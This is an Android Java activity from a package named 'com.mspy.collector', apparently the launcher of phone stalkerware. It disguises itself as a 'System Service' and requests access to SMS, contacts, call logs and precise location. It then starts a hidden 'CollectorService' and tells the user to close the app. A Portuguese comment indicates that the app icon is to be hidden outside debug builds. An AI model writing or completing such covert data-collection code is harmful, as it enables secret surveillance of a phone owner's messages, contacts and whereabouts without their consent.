package com.mspy.collector;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.widget.Toast;
import androidx.core.app.ActivityCompat;
import com.mspy.collector.services.CollectorService;

public class MainActivity extends Activity {
    private static final int PERM_REQUEST = 100;
    private static final String[] PERMISSIONS = {
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.POST_NOTIFICATIONS,
    };
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // Cria tela simples
        android.widget.LinearLayout layout = new android.widget.LinearLayout(this);
        layout.setOrientation(android.widget.LinearLayout.VERTICAL);
        layout.setPadding(50, 50, 50, 50);
        
        android.widget.TextView tv = new android.widget.TextView(this);
        tv.setText("System Service\n\nIniciando coleta de dados...\n\nVocê pode fechar esta tela.");
        tv.setTextSize(18);
        layout.addView(tv);
        
        setContentView(layout);
        
        Toast.makeText(this, "System Service iniciando...", Toast.LENGTH_LONG).show();
        ActivityCompat.requestPermissions(this, PERMISSIONS, PERM_REQUEST);
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERM_REQUEST) {
            Toast.makeText(this, "Permissões OK! Iniciando serviço...", Toast.LENGTH_SHORT).show();
            try {
                startForegroundService(new Intent(this, CollectorService.class));
                Toast.makeText(this, "✓ Serviço RODANDO! Feche este app.", Toast.LENGTH_LONG).show();
            } catch (Exception e) {
                Toast.makeText(this, "ERRO: " + e.getMessage(), Toast.LENGTH_LONG).show();
            }
            // NÃO desabilita ícone para debug
            finish();
        }
    }
}
